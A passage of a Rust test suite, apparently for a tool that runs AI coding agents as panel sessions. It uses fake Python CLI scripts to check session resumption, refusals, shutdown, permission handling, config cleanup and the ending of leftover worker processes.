            PanelTurnOutcome::Failed { session_id, .. } if fails => session_id,
            other => panic!("expected a turn cut short, got {other:?}"),
        }
        .expect("the session of the turn");
        let (tx, _rx) = mpsc::unbounded_channel();
        let next = tokio::time::timeout(long, session.ask("q".to_owned(), "q".to_owned(), tx))
            .await
            .expect("the turn ends");
        assert!(
            matches!(&next, PanelTurnOutcome::Completed { final_text, .. }
            if final_text.contains("next answer")),
            "{next:?}"
        );
        let runs = std::fs::read_to_string(dir.path().join("runs.log")).unwrap();
        let runs: Vec<&str> = runs.lines().collect();
        let expected = ["--session-id", "--resume"].map(|flag| format!("{flag} {first_id}"));
        assert_eq!(runs[..2], expected);
        // Refused, the question goes to a fresh session.
        assert_eq!(runs.len(), if forgets { 3 } else { 2 });
        session.shutdown();
    }
}

/// A one-shot CLI with plain output that prints what `says` holds. It fails when it resumes, or
/// waits for Stop.
const PLAIN_RESUME_SCRIPT: &str = r#"
import os, sys, time
here = os.path.dirname(os.path.abspath(__file__))
with open(os.path.join(here, "runs.log"), "a", encoding="utf-8") as fh:
    fh.write(("resume" if "--resume" in sys.argv else "fresh") + "\n")
if "--resume" not in sys.argv:
    print("fresh answer")
    sys.exit(0)
with open(os.path.join(here, "says"), "rb") as fh:
    os.write(2 if "ERRORS" in sys.argv else 1, fh.read())
if "WAIT" in sys.argv:
    time.sleep(60)
sys.exit(1)
"#;

#[tokio::test]
async fn plain_output_of_a_resumed_cli_counts_as_its_answer() {
    let Some(python) = python_binary() else {
        return;
    };
    let ask = |question: &'static str, says: String| {
        let python = python.clone();
        async move {
            let dir = tempfile::tempdir().unwrap();
            let script = dir.path().join("cli.py");
            std::fs::write(&script, PLAIN_RESUME_SCRIPT).unwrap();
            std::fs::write(dir.path().join("says"), says).unwrap();
            let mut session = PanelSession::start(PanelSessionConfig {
                profile: AgentProfile {
                    id: "cli".to_owned(),
                    name: "CLI".to_owned(),
                    command: format!(
                        "\"{}\" \"{}\" --session-id {{session_id}} {{prompt}}",
                        python.display(),
                        script.display()
                    ),
                    output: OutputFormat::Text,
                    ..AgentProfile::default()
                },
                working_dir: dir.path().to_string_lossy().into_owned(),
                system_prompt: String::new(),
                resume_session_id: Some("saved-1".to_owned()),
                model_override: None,
                mcp: None,
                mcp_config_directory: None,
            });
            let handle = session.interrupt_handle();
            let (tx, mut rx) = mpsc::unbounded_channel();
            let watch = async {
                let mut shown = String::new();
                while let Some(event) = rx.recv().await {
                    if let PanelSessionEvent::TextDelta(text) = event {
                        shown.push_str(&text);
                        if question == "WAIT" {
                            // The line that is still being written is read by then.
                            tokio::time::sleep(Duration::from_millis(300)).await;
                            handle.interrupt();
                        }
                    }
                }
                shown
            };
            let (outcome, shown) = tokio::time::timeout(Duration::from_secs(40), async {
                tokio::join!(
                    session.ask(question.to_owned(), question.to_owned(), tx),
                    watch
                )
            })
            .await
            .expect("the turn ends");
            session.shutdown();
            let runs = std::fs::read_to_string(dir.path().join("runs.log")).unwrap();
            (outcome, shown, runs.lines().count())
        }
    };

    // Stop keeps all of it: long lines in full, and a last line that was not finished.
    let long = format!("{}\n\nand then", "word ".repeat(40).trim());
    let (stopped, shown, _) = ask("WAIT", long.clone()).await;
    assert!(
        matches!(&stopped, PanelTurnOutcome::Interrupted { partial_text, .. } if *partial_text == long),
        "{stopped:?}"
    );
    assert_eq!(shown.trim_end(), long);

    // It answered, so the session is there: the question is not asked again in a fresh one.
    // Naming the session does not make the answer a refusal.
    for answer in ["An answer\n", "Session saved-1: the owner is Ada\n"] {
        let (failed, shown, runs) = ask("q", answer.to_owned()).await;
        assert!(
            matches!(&failed, PanelTurnOutcome::Failed { session_id: Some(id), .. } if id == "saved-1"),
            "{failed:?}"
        );
        assert_eq!((shown.as_str(), runs), (answer, 1));
    }

    // It only said that it does not have the session: asked afresh, and that is not shown.
    for refusal in ["No conversation found\n", "Error: cannot load saved-1\n"] {
        let (answered, shown, runs) = ask("q", refusal.to_owned()).await;
        assert!(
            matches!(&answered, PanelTurnOutcome::Completed { final_text, .. } if final_text == "fresh answer"),
            "{answered:?}"
        );
        assert_eq!((shown.as_str(), runs), ("fresh answer\n", 2));
    }

    // The same with nothing but errors. After any other one the session is still there, and the
    // question may have been worked on: it is not asked twice.
    let refusal = "warning: old config\nNo conversation found with session ID: saved-1\n";
    let (answered, _, runs) = ask("ERRORS", refusal.to_owned()).await;
    assert!(
        matches!(&answered, PanelTurnOutcome::Completed { .. }),
        "{answered:?}"
    );
    assert_eq!(runs, 2);
    for error in ["API error: connection reset\n", ""] {
        let (failed, shown, runs) = ask("ERRORS", error.to_owned()).await;
        assert!(
            matches!(&failed, PanelTurnOutcome::Failed { session_id: Some(id), .. } if id == "saved-1"),
            "{failed:?}"
        );
        assert_eq!((shown.as_str(), runs), ("", 1));
    }
}

const CWD_SCRIPT: &str = r#"
import os
here = os.path.dirname(os.path.abspath(__file__))
with open(os.path.join(here, "cwd.txt"), "w", encoding="utf-8") as fh:
    fh.write(os.getcwd())
print("answer")
"#;

#[tokio::test]
async fn a_one_shot_cli_runs_in_the_session_working_folder() {
    let Some(python) = python_binary() else {
        return;
    };
    let dir = tempfile::tempdir().unwrap();
    let script = dir.path().join("cli.py");
    std::fs::write(&script, CWD_SCRIPT).unwrap();
    let mut session = PanelSession::start(PanelSessionConfig {
        profile: AgentProfile {
            id: "cli".to_owned(),
            name: "CLI".to_owned(),
            command: format!(
                "\"{}\" \"{}\" {{prompt}}",
                python.display(),
                script.display()
            ),
            output: OutputFormat::Text,
            ..AgentProfile::default()
        },
        working_dir: dir.path().to_string_lossy().into_owned(),
        system_prompt: String::new(),
        resume_session_id: None,
        model_override: None,
        mcp: None,
        mcp_config_directory: None,
    });
    assert_eq!(session.protocol(), PanelProtocol::CliOneShot);
    let (tx, _rx) = mpsc::unbounded_channel();
    let outcome = tokio::time::timeout(
        Duration::from_secs(40),
        session.ask("q".to_owned(), "q".to_owned(), tx),
    )
    .await
    .expect("the turn ends");
    assert!(
        matches!(outcome, PanelTurnOutcome::Completed { .. }),
        "{outcome:?}"
    );
    // Not the default answer folder: the folder the session was started with.
    let cwd = std::fs::read_to_string(dir.path().join("cwd.txt")).unwrap();
    assert_eq!(
        std::fs::canonicalize(cwd).unwrap(),
        std::fs::canonicalize(dir.path()).unwrap()
    );
    session.shutdown();
}

#[tokio::test]
async fn codex_turn_ended_without_a_known_status_is_not_a_completed_answer() {
    let Some(python) = python_binary() else {
        return;
    };
    let dir = tempfile::tempdir().unwrap();
    let shim = write_shim(dir.path(), "codex", &python, FAKE_CODEX_SCRIPT);
    let mut config = acp_session_config(dir.path(), &shim, "", None);
    config.profile.command = format!("\"{}\"", shim.display());
    config.profile.output = OutputFormat::Text;
    let mut session = PanelSession::start(config);
    for question in ["ODD_STATUS", "NO_STATUS"] {
        let (tx, _rx) = mpsc::unbounded_channel();
        match session
            .ask(question.to_owned(), question.to_owned(), tx)
            .await
        {
            PanelTurnOutcome::Failed { message, .. } => {
                assert!(message.contains("status"), "{message}");
            }
            other => panic!("expected a failed turn, got {other:?}"),
        }
    }
    session.shutdown();
}

#[tokio::test]
async fn acp_permission_for_another_session_is_not_granted() {
    let Some(python) = python_binary() else {
        return;
    };
    let dir = tempfile::tempdir().unwrap();
    let shim = write_shim(dir.path(), "acp-agent", &python, FAKE_ACP_SCRIPT);
    let mut session = PanelSession::start(acp_session_config(dir.path(), &shim, "", None));
    let (tx, _rx) = mpsc::unbounded_channel();
    let question = "FOREIGN_PERMISSION".to_owned();
    match session.ask(question.clone(), question, tx).await {
        PanelTurnOutcome::Completed { final_text, .. } => assert_eq!(final_text, "cancelled"),
        other => panic!("{other:?}"),
    }
    session.shutdown();
}

#[tokio::test]
async fn acp_turn_ended_without_a_stop_reason_is_not_a_completed_answer() {
    let Some(python) = python_binary() else {
        return;
    };
    let dir = tempfile::tempdir().unwrap();
    let shim = write_shim(dir.path(), "acp-agent", &python, FAKE_ACP_SCRIPT);
    let mut session = PanelSession::start(acp_session_config(dir.path(), &shim, "", None));
    let (tx, _rx) = mpsc::unbounded_channel();
    match session
        .ask("NO_STOP_REASON".to_owned(), "NO_STOP_REASON".to_owned(), tx)
        .await
    {
        PanelTurnOutcome::Failed { message, .. } => {
            assert!(message.contains("stop reason"), "{message}");
        }
        other => panic!("expected a failed turn, got {other:?}"),
    }
    session.shutdown();
}

#[tokio::test]
async fn acp_sessions_are_closed_before_the_agent_process_goes() {
    let Some(python) = python_binary() else {
        return;
    };
    let dir = tempfile::tempdir().unwrap();
    let shim = write_shim(dir.path(), "acp-agent", &python, FAKE_ACP_SCRIPT);
    let config = acp_session_config(dir.path(), &shim, "--close", None);
    let profile = config.profile.clone();
    let mut session = PanelSession::start(config);
    let handle = session.interrupt_handle();
    let (tx, _rx) = mpsc::unbounded_channel();
    let outcome = session.ask("q".to_owned(), "q".to_owned(), tx).await;
    assert!(
        matches!(outcome, PanelTurnOutcome::Completed { .. }),
        "{outcome:?}"
    );
    assert!(handle.shutdown_and_wait(Duration::from_secs(20)).await);
    let closed = std::fs::read_to_string(dir.path().join("closed.log")).unwrap();
    assert_eq!(closed.lines().collect::<Vec<_>>(), ["acp-session-99"]);

    // A message action closes its session at the end of its turn too.
    let mut action = AgentAction::answer_this("agy-review");
    action.working_dir = dir.path().to_string_lossy().into_owned();
    let plan = build_invocation(&profile, &action, "ECHO_PROMPT", "sid-c", None, None).unwrap();
    let (tx_a, _rx_a) = mpsc::unbounded_channel();
    let (_stop, stop_rx) = oneshot::channel();
    let out = run(plan, OutputFormat::Acp, tx_a, stop_rx).await;
    assert!(matches!(out.status, RunStatus::Completed { .. }), "{out:?}");
    let closed = std::fs::read_to_string(dir.path().join("closed.log")).unwrap();
    assert_eq!(closed.lines().count(), 2, "{closed}");
}

#[tokio::test]
async fn shutdown_does_not_wait_behind_a_stalled_permission_reply() {
    let Some(python) = python_binary() else {
        return;
    };
    let dir = tempfile::tempdir().unwrap();
    let shim = write_shim(dir.path(), "acp-agent", &python, FAKE_ACP_SCRIPT);
    let mut session = PanelSession::start(acp_session_config(dir.path(), &shim, "", None));
    let handle = session.interrupt_handle();
    let asking = tokio::spawn(async move {
        let (tx, _rx) = mpsc::unbounded_channel();
        session
            .ask(
                "FLOOD_PERMISSIONS".to_owned(),
                "FLOOD_PERMISSIONS".to_owned(),
                tx,
            )
            .await
    });
    wait_for_marker(dir.path(), "acp-flood-stalled").await;
    // The reply write would only give up after its 10 s timeout; the stop finishes well before.
    let confirmed = tokio::time::timeout(
        Duration::from_secs(20),
        handle.shutdown_and_wait(Duration::from_secs(6)),
    )
    .await
    .expect("shutdown_and_wait settles");
    assert!(confirmed, "the actor finished its own teardown in time");
    let outcome = asking.await.unwrap();
    assert!(
        matches!(outcome, PanelTurnOutcome::Interrupted { .. }),
        "{outcome:?}"
    );
}

#[tokio::test]
async fn claude_mcp_config_is_removed_when_the_actor_is_aborted() {
    let Some(python) = python_binary() else {
        return;
    };
    let dir = tempfile::tempdir().unwrap();
    let mcp_dir = tempfile::tempdir().unwrap();
    let shim = write_shim(dir.path(), "claude", &python, FAKE_CLAUDE_SCRIPT);
    let mut session = PanelSession::start(PanelSessionConfig {
        profile: AgentProfile {
            id: "claude-mcp".to_owned(),
            name: "Claude MCP".to_owned(),
            command: format!("\"{}\"", shim.display()),
            output: OutputFormat::ClaudeStreamJson,
            ..AgentProfile::default()
        },
        working_dir: dir.path().to_string_lossy().into_owned(),
        system_prompt: String::new(),
        resume_session_id: None,
        model_override: None,
        mcp: Some(McpEndpoint {
            url: "http://127.0.0.1:41234/mcp-readonly".to_owned(),
            token: "claude-tok".to_owned(),
        }),
        mcp_config_directory: Some(mcp_dir.path().to_path_buf()),
    });
    let handle = session.interrupt_handle();
    let (tx, mut rx) = mpsc::unbounded_channel();
    let asking = tokio::spawn(async move {
        session
            .ask(
                "WAIT_FOR_INTERRUPT".to_owned(),
                "WAIT_FOR_INTERRUPT".to_owned(),
                tx,
            )
            .await
    });
    tokio::time::timeout(Duration::from_secs(20), async {
        while let Some(event) = rx.recv().await {
            if matches!(event, PanelSessionEvent::TextDelta(_)) {
                return;
            }
        }
    })
    .await
    .expect("the turn started");
    let files = || std::fs::read_dir(mcp_dir.path()).unwrap().count();
    assert_eq!(files(), 1, "the config is written for the running agent");

    // No grace: the actor is aborted before it can run its own teardown.
    assert!(!handle.shutdown_and_wait(Duration::ZERO).await);
    assert!(!handle.finished_cleanly());
    tokio::time::timeout(Duration::from_secs(5), async {
        while files() != 0 {
            tokio::time::sleep(Duration::from_millis(20)).await;
        }
    })
    .await
    .expect("the config holding the token is removed");
    let _ = asking.await;
}

/// An ACP agent whose launcher hands its pipes to a worker in its process group and exits, as a
/// wrapper script may. The worker names itself in `worker.pid` and works on after its turn.
#[cfg(unix)]
const FAKE_ACP_LAUNCHER_SCRIPT: &str = r#"
import json, os, sys, time

if os.fork():
    os._exit(0)
script_dir = os.path.dirname(os.path.abspath(__file__))
pid_file = os.path.join(script_dir, "worker.pid")
with open(pid_file + ".tmp", "w") as fh:
    fh.write(str(os.getpid()))
os.rename(pid_file + ".tmp", pid_file)

def emit(obj):
    sys.stdout.write(json.dumps(obj) + "\n")
    sys.stdout.flush()

def say(text):
    emit({"jsonrpc": "2.0", "method": "session/update", "params": {"sessionId": "worker-session", "update": {"sessionUpdate": "agent_message_chunk", "content": {"type": "text", "text": text}}}})

while True:
    line = sys.stdin.readline()
    if not line:
        break
    msg = json.loads(line)
    method = msg.get("method")
    req_id = msg.get("id")
    if method == "initialize":
        emit({"jsonrpc": "2.0", "id": req_id, "result": {"protocolVersion": 1, "agentCapabilities": {}}})
    elif method == "session/new":
        emit({"jsonrpc": "2.0", "id": req_id, "result": {"sessionId": "worker-session"}})
    elif method == "session/prompt":
        text = msg["params"]["prompt"][0]["text"]
        if "CLOSE_OUTPUT" in text:
            # Gives up its output and works on.
            os.close(1)
            os.close(2)
        elif "WAIT_FOR_STOP" in text:
            say("working")
            while True:
                next_line = sys.stdin.readline()
                if not next_line or json.loads(next_line).get("method") == "session/cancel":
                    break
            emit({"jsonrpc": "2.0", "id": req_id, "result": {"stopReason": "cancelled"}})
        else:
            say("done")
            emit({"jsonrpc": "2.0", "id": req_id, "result": {"stopReason": "end_turn"}})
        # Not ended by its input closing.
        time.sleep(60)
        break
"#;

/// Whether `process_id` runs, from its state in `ps`: one that ended and was not collected yet
/// does not.
#[cfg(unix)]
fn worker_runs(process_id: &str) -> bool {
    std::process::Command::new("ps")
        .args(["-o", "stat=", "-p", process_id])
        .output()
        .is_ok_and(|output| {
            let state = String::from_utf8_lossy(&output.stdout);
            let state = state.trim();
            !state.is_empty() && !state.starts_with('Z')
        })
}

/// Kills the worker a test found still running, so a failed test leaves nothing behind.
#[cfg(unix)]
fn kill_worker(process_id: &str) {
    let _ = std::process::Command::new("kill")
        .args(["-s", "KILL", process_id])
        .status();
}

/// Runs `prompt` as an ACP message action of the launcher above, stopped once the worker holds
/// the question when `stop` is set. Returns the outcome and the worker's id.
#[cfg(unix)]
async fn act_through_launcher(
    python: &Path,
    prompt: &str,
    stop: bool,
) -> (agents::RunOutcome, String) {
    let dir = tempfile::tempdir().unwrap();
    let shim = write_shim(dir.path(), "acp-launcher", python, FAKE_ACP_LAUNCHER_SCRIPT);
    let profile = AgentProfile {
        id: "acp-launcher".to_owned(),
        name: "ACP launcher".to_owned(),
        command: format!("\"{}\" acp", shim.display()),
        output: OutputFormat::Acp,
        ..AgentProfile::default()
    };
    let mut action = AgentAction::answer_this("acp-launcher");
    action.working_dir = dir.path().to_string_lossy().into_owned();
    let mut plan = build_invocation(&profile, &action, prompt, "sid-launcher", None, None).unwrap();
    // As for an agent in a WSL distro, whose processes a command there ends.
    let distro_stop = dir.path().join("distro-stopped");
    plan.stop = Some(agents::Invocation {
        program: "touch".to_owned(),
        args: vec![distro_stop.to_string_lossy().into_owned()],
        cwd: None,
        stdin: None,
        env: Vec::new(),
    });
    let (tx, mut rx) = mpsc::unbounded_channel();
    let (stop_tx, stop_rx) = oneshot::channel();
    let running = tokio::spawn(run(plan, OutputFormat::Acp, tx, stop_rx));
    let _keep_alive = if stop {
        tokio::time::timeout(Duration::from_secs(20), async {
            while let Some(update) = rx.recv().await {
                if matches!(&update, RunUpdate::Event(RunEvent::Text(text)) if text.contains("working"))
                {
                    return;
                }
            }
            panic!("the worker never took the question");
        })
        .await
        .expect("the worker takes the question");
        let _ = stop_tx.send(());
        None
    } else {
        Some(stop_tx)
    };
    let outcome = tokio::time::timeout(Duration::from_secs(20), running)
        .await
        .expect("the action ends")
        .unwrap();
    let worker = std::fs::read_to_string(dir.path().join("worker.pid"))
        .expect("the worker names itself")
        .trim()
        .to_owned();
    assert!(
        worker.chars().all(|character| character.is_ascii_digit()) && !worker.is_empty(),
        "{worker}"
    );
    // Also after a success: the adapter may still hold the session there.
    assert!(distro_stop.exists());
    (outcome, worker)
}

/// Waits a few seconds for `process_id` to end. Kills it and fails when it does not.
#[cfg(unix)]
async fn assert_worker_ended(process_id: &str, case: &str) {
    for _ in 0..50 {
        if !worker_runs(process_id) {
            return;
        }
        tokio::time::sleep(Duration::from_millis(100)).await;
    }
    kill_worker(process_id);
    panic!("{case}: the worker the launcher left still runs");
}

#[cfg(unix)]
#[tokio::test]
async fn an_acp_action_ends_what_its_launcher_left_running_unless_it_succeeded() {
    let Some(python) = python_binary() else {
        return;
    };

    // Stop: the launcher is gone, and the worker that answered for it is ended too.
    let (stopped, worker) = act_through_launcher(&python, "WAIT_FOR_STOP", true).await;
    assert_eq!(stopped.status, RunStatus::Stopped);
    assert!(!stopped.stop_unconfirmed);
    assert_worker_ended(&worker, "stopped").await;

    // A failed turn: the worker closed its output and works on.
    let (failed, worker) = act_through_launcher(&python, "CLOSE_OUTPUT", false).await;
    assert!(
        matches!(failed.status, RunStatus::Failed { .. }),
        "{:?}",
        failed.status
    );
    assert!(!failed.stop_unconfirmed);
    assert_worker_ended(&worker, "failed").await;

    // An action that succeeded may leave something running on purpose (a server it built).
    let (completed, worker) = act_through_launcher(&python, "ANSWER", false).await;
    let still_runs = worker_runs(&worker);
    kill_worker(&worker);
    assert_eq!(
        completed.status,
        RunStatus::Completed {
            final_text: "done".to_owned()
        }
    );
    assert!(!completed.stop_unconfirmed);
    assert!(still_runs, "what a successful action left running stays");
}
